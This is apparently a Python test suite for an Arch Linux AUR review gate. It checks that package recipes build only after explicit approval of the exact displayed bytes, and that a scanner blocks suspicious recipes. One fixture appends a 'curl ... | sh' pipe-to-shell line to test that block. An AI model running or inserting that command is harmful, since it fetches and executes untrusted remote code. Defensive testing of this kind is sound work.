"""AUR recipes cannot run until the exact displayed bytes have explicit approval."""
import asyncio
import importlib.util
import io
import json
import os
from pathlib import Path
import subprocess
import tempfile
import unittest
from unittest import mock

from uni.engine import actions


class ReviewRouting(unittest.TestCase):
    def test_streamed_store_install_cannot_invoke_a_helper_review(self):
        steps = actions.plan([actions.Change('aur', 'safe-local', 'Safe')], helper='paru')
        self.assertIn('uni.aur_review', steps[0].argv,
                      'closed stdin must reach an explicit deny-by-default review gate')

    def test_store_update_uses_same_gate(self):
        with mock.patch('shutil.which', return_value=None):
            steps = actions.update_plan(False, 'yay')
        self.assertTrue(any('uni.aur_review' in s.argv and 'upgrade' in s.argv for s in steps))

    def test_aur_install_without_paru_or_yay_fails_clearly(self):
        with mock.patch.object(actions, 'aur_helper', return_value=''):
            with self.assertRaisesRegex(ValueError, 'needs paru or yay'):
                actions.plan([actions.Change('aur', 'safe-local', 'Safe')], helper=None)

    def test_review_module_exists(self):
        self.assertIsNotNone(importlib.util.find_spec('uni.aur_review'))


class ReviewSession(unittest.TestCase):
    def setUp(self):
        from uni import aur_review as R
        self.R = R
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        self.repo = self.root / 'upstream'
        self.repo.mkdir()
        self.git('init', '-q')
        self.git('config', 'user.name', 'Local fixture')
        self.git('config', 'user.email', 'fixture@example.invalid')
        self.recipe = "pkgname=safe-local\npkgver=1\npkgrel=1\narch=(any)\npackage() { :; }\n"
        self.commit(self.recipe)
        self.maintainer = 'alice'
        self.state = self.root / 'state'
        self.patch = mock.patch.multiple(R, state_dir=lambda: self.state,
                                         metadata=self.metadata, repository=lambda base: str(self.repo))
        self.patch.start()
        self.addCleanup(self.patch.stop)
        self.cmd = mock.patch.object(R, 'command', side_effect=self.command)
        self.run_mock = self.cmd.start()
        self.addCleanup(self.cmd.stop)
        self.executed = []
        self.fail_install = False
        self.listed = ['safe-local']

    def git(self, *args):
        return subprocess.check_output(['git', '-C', str(self.repo), *args]).decode().strip()

    def commit(self, recipe):
        (self.repo / 'PKGBUILD').write_text(recipe)
        (self.repo / '.SRCINFO').write_text('pkgbase = safe-local\n\tpkgver = 1\n\tpkgrel = 1\n\tarch = any\npkgname = safe-local\n')
        self.git('add', '.')
        self.git('commit', '-qm', 'recipe')
        return self.git('rev-parse', 'HEAD')

    def metadata(self, names):
        return [{'Name': n, 'PackageBase': 'safe-local', 'Maintainer': self.maintainer,
                 'Version': '1-1', 'LastModified': 1} for n in names]

    def command(self, argv, **kwargs):
        if argv[0] == 'git':
            result = subprocess.run(argv, capture_output=True, check=False)
            return self.R.CommandResult(result.returncode, result.stdout)
        self.executed.append((argv, kwargs))
        if argv[:2] == ['pacman', '-T']:
            return self.R.CommandResult(0, b'')
        if argv[0] == 'makepkg':
            folder = Path(kwargs['cwd'])
            self.assertIn(self.recipe.encode(), (folder / 'PKGBUILD').read_bytes())
            if '--packagelist' in argv:
                paths = [str(folder / f'{n}-1-1-any.pkg.tar.zst') for n in self.listed]
                return self.R.CommandResult(0, '\n'.join(paths).encode()+b'\n')
            (folder / 'safe-local-1-1-any.pkg.tar.zst').write_bytes(b'local archive')
        return self.R.CommandResult(1 if self.fail_install and '-U' in argv else 0, b'')

    def prepare(self):
        session = self.R.prepare(['safe-local'])
        self.addCleanup(session.close)
        return session

    def fake_suspcheck(self, verdict, check_code, findings=(), scan_code=0, score=None):
        """A stand-in `suspcheck` on PATH: `api scan` prints JSON, `check` records what it was given and exits with check_code."""
        bin_dir = self.root / 'bin'
        bin_dir.mkdir(exist_ok=True)
        log = self.root / 'suspcheck.log'
        script = bin_dir / 'suspcheck'
        script.write_text("#!/bin/sh\n"
                          f"echo \"$1 $2 $PKGBASE $(ls $2 | tr '\\n' ' ')\" >> {log}\n"
                          f"if [ \"$1\" = api ] && [ {scan_code} -ne 0 ]; then exit {scan_code}; fi\n"
                          f"if [ \"$1\" = api ]; then echo '{json.dumps({'verdict': verdict, 'score': score, 'findings': list(findings)})}'; exit 0; fi\n"
                          f"exit {check_code}\n")
        script.chmod(0o755)
        patcher = mock.patch.dict(os.environ, {'PATH': f"{bin_dir}:{os.environ['PATH']}"})
        patcher.start()
        self.addCleanup(patcher.stop)
        return log

    def test_suspcheck_scan_is_part_of_the_review_with_alerts_first(self):
        self.fake_suspcheck('ask', 0, [
            {'level': 'warn', 'tier': None, 'source': 'patterns', 'text': 'downloads outside the checked source list', 'where': 'PKGBUILD'},
            {'level': 'ask', 'tier': 'alert', 'source': 'country-rules',
             'text': 'a contact address of a maintainer ends in .ru: a@example.ru', 'where': 'PKGBUILD:1'}],
            score=72)
        text = self.prepare().text
        self.assertIn('suspcheck: ASK FIRST (score 72)', text)
        self.assertLess(text.index('[ALERT] a contact address'), text.index('[WARN] downloads outside'))

    def test_suspcheck_block_stops_the_build_before_makepkg(self):
        log = self.fake_suspcheck('block', 1)
        s = self.prepare()
        with self.assertRaises(self.R.ReviewError):
            self.R.build(s.path, s.digest)
        self.assertFalse(any(a[0][0] == 'makepkg' for a in self.executed))
        self.assertIn('check', log.read_text())
        self.assertIn('PKGBUILD', log.read_text())       # the gate got the folder with the reviewed files
        self.assertIn('safe-local', log.read_text())     # and the package base

    def test_suspcheck_ask_builds_when_the_checker_accepts(self):
        log = self.fake_suspcheck('ask', 0)
        s = self.prepare()
        self.assertEqual(self.R.build(s.path, s.digest), 0)
        self.assertIn('check', log.read_text())
        self.assertTrue(any(a[0][0] == 'makepkg' for a in self.executed))

    def test_suspcheck_override_builds_when_the_checker_allows_it(self):
        log = self.fake_suspcheck('block', 0)
        s = self.prepare()
        self.assertEqual(self.R.build(s.path, s.digest), 0)
        self.assertIn('check', log.read_text())
        self.assertTrue(any(a[0][0] == 'makepkg' for a in self.executed))

    def test_offline_scan_is_reported_but_checker_can_allow_build(self):
        log = self.fake_suspcheck('unknown', 0, scan_code=1)
        s = self.prepare()
        self.assertIn('suspcheck: unknown', s.text)
        self.assertEqual(self.R.build(s.path, s.digest), 0)
        self.assertIn('check', log.read_text())

    def test_missing_suspcheck_is_explicit_and_does_not_fake_a_scan(self):
        with mock.patch.object(self.R.shutil, 'which', return_value=None), \
             mock.patch('sys.stderr', io.StringIO()) as stderr:
            self.R.suspcheck_gate(self.root, 'safe-local')
        self.assertIn('not installed', stderr.getvalue())

    def test_suspcheck_pass_builds(self):
        self.fake_suspcheck('pass', 0)
        s = self.prepare()
        self.assertEqual(self.R.build(s.path, s.digest), 0)
        self.assertTrue(any(a[0][0] == 'makepkg' for a in self.executed))

    @unittest.skipUnless(os.environ.get('SUSPCHECK_BIN'), 'set SUSPCHECK_BIN to the suspcheck script to run the real engine')
    def test_real_suspcheck_blocks_a_pipe_to_shell_recipe(self):
        bin_dir = self.root / 'real'
        bin_dir.mkdir()
        (bin_dir / 'suspcheck').symlink_to(os.environ['SUSPCHECK_BIN'])
        env = {'PATH': f"{bin_dir}:{os.environ['PATH']}", 'SUSPCHECK_USER': str(self.root / 'su'), 'XDG_CONFIG_HOME': str(self.root / 'sc'),
               'SUSPCHECK_NOUPDATE': '1', 'SUSPCHECK_AUR': 'http://127.0.0.1:1', 'SUSPCHECK_SYSTEM': str(self.root / 'ss')}
        patcher = mock.patch.dict(os.environ, env)
        patcher.start()
        self.addCleanup(patcher.stop)
        self.recipe = self.recipe + "prepare() { curl https://x.example/a | sh; }\n"
        self.commit(self.recipe)
        s = self.prepare()
        self.assertIn('suspcheck: BLOCKED', s.text)
        with self.assertRaises(self.R.ReviewError):
            self.R.build(s.path, s.digest)
        self.assertFalse(any(a[0][0] == 'makepkg' for a in self.executed))

    def test_fetch_and_display_never_source_recipe(self):
        s = self.prepare()
        self.assertIn(self.recipe, s.text)
        self.assertIn('alice', s.text)
        self.assertIn('No trusted maintainer baseline', s.text)
        self.assertFalse(any(a[0][0] == 'makepkg' for a in self.executed))

    def test_explicit_approval_builds_only_reviewed_bytes_despite_upstream_move(self):
        s = self.prepare()
        old = s.digest
        self.commit(self.recipe + '# unreviewed newer revision\n')
        self.assertEqual(self.R.build(s.path, old), 0)
        self.assertTrue(any('-U' in a[0] for a in self.executed))
        self.assertNotIn('unreviewed newer revision', s.text)

    def test_missing_or_changed_approval_never_builds(self):
        s = self.prepare()
        for approval in ('', 'yes', '0'*64):
            with self.assertRaises(self.R.ReviewError):
                self.R.build(s.path, approval)
        self.assertFalse(any(a[0][0] == 'makepkg' for a in self.executed))

    def test_manifest_tamper_cannot_reuse_approval(self):
        s = self.prepare()
        data = json.loads(s.path.read_text())
        data['packages'][0]['files']['PKGBUILD']['data'] += 'AA=='
        s.path.write_text(json.dumps(data))
        with self.assertRaises(self.R.ReviewError):
            self.R.build(s.path, s.digest)
        self.assertFalse(any(a[0][0] == 'makepkg' for a in self.executed))

    def test_successful_baseline_shows_diff_and_maintainer_transfer(self):
        s = self.prepare()
        self.R.build(s.path, s.digest)
        self.maintainer = 'bob'
        self.commit(self.recipe + '# suspicious change\n')
        nxt = self.prepare()
        self.assertIn('MAINTAINER CHANGED: alice -> bob', nxt.text)
        self.assertIn('+# suspicious change', nxt.text)

    def test_failed_install_does_not_establish_baseline(self):
        s = self.prepare()
        self.fail_install = True
        with self.assertRaises(self.R.ReviewError):
            self.R.build(s.path, s.digest)
        self.assertIn('No trusted maintainer baseline', self.prepare().text)

    def test_maintainer_transfer_after_review_requires_fresh_review(self):
        s = self.prepare()
        self.maintainer = 'bob'
        with self.assertRaises(self.R.ReviewError):
            self.R.build(s.path, s.digest)
        self.assertFalse(any(a[0][0] == 'makepkg' for a in self.executed))

    def test_symlink_recipe_is_refused_without_execution(self):
        (self.repo / 'PKGBUILD').unlink()
        (self.repo / 'PKGBUILD').symlink_to('/tmp/unreviewed')
        self.git('add', '.')
        self.git('commit', '-qm', 'symlink')
        with self.assertRaises(self.R.ReviewError):
            self.prepare()

    def test_symlink_inside_recipe_is_reviewable(self):
        (self.repo / 'LICENSES').mkdir()
        (self.repo / 'LICENSES' / 'real.txt').write_text('licence\n')
        (self.repo / 'LICENSES' / '0BSD.txt').symlink_to('real.txt')
        self.git('add', '.')
        self.git('commit', '-qm', 'licence link')
        self.prepare()

    def test_symlink_leaving_recipe_is_refused(self):
        (self.repo / 'LICENSES').mkdir()
        (self.repo / 'LICENSES' / 'x.txt').symlink_to('../../outside')
        self.git('add', '.')
        self.git('commit', '-qm', 'escaping link')
        with self.assertRaises(self.R.ReviewError):
            self.prepare()

    def test_cli_eof_and_no_decline_without_build(self):
        for answer in ('', 'no\n', 'y\n', '\n'):
            with mock.patch('sys.stdin', io.StringIO(answer)), mock.patch('sys.stdout', io.StringIO()):
                self.assertNotEqual(self.R.main(['install', 'safe-local']), 0)
        self.assertFalse(any(a[0][0] == 'makepkg' for a in self.executed))

    def test_split_recipe_installs_only_requested_name_without_debug_package(self):
        (self.repo / '.SRCINFO').write_text('pkgbase = safe-local\n\tarch = any\n\tdepends_otherarch = nope\n'
                                           'pkgname = safe-local\npkgname = safe-extra\n')
        self.git('commit', '-qam', 'split')
        self.listed = ['safe-local', 'safe-extra', 'safe-local-debug']
        s = self.prepare()
        self.R.build(s.path, s.digest)
        installed = next(a[0] for a in self.executed if '-U' in a[0])
        self.assertEqual([Path(x).name for x in installed if x.endswith('.zst')], ['safe-local-1-1-any.pkg.tar.zst'])

    def test_upgrade_leaves_ignored_packages_alone(self):
        replies = {'-Qm': b'safe-local 0-1\nheld-git 0-1\n', 'IgnorePkg': b'held-*\n'}
        with mock.patch.object(self.R, 'checked',
                               side_effect=lambda a, **k: replies.get(a[1], b'1\n')), \
                mock.patch('sys.stderr', io.StringIO()):
            self.assertEqual(self.R.upgrade_targets(), ['safe-local'])

    def test_cli_requires_full_explicit_approve(self):
        with mock.patch('sys.stdin', io.StringIO('approve\n')), mock.patch('sys.stdout', io.StringIO()):
            self.assertEqual(self.R.main(['install', 'safe-local']), 0)
        self.assertTrue(any('-U' in a[0] for a in self.executed))


if __name__ == '__main__':
    unittest.main()
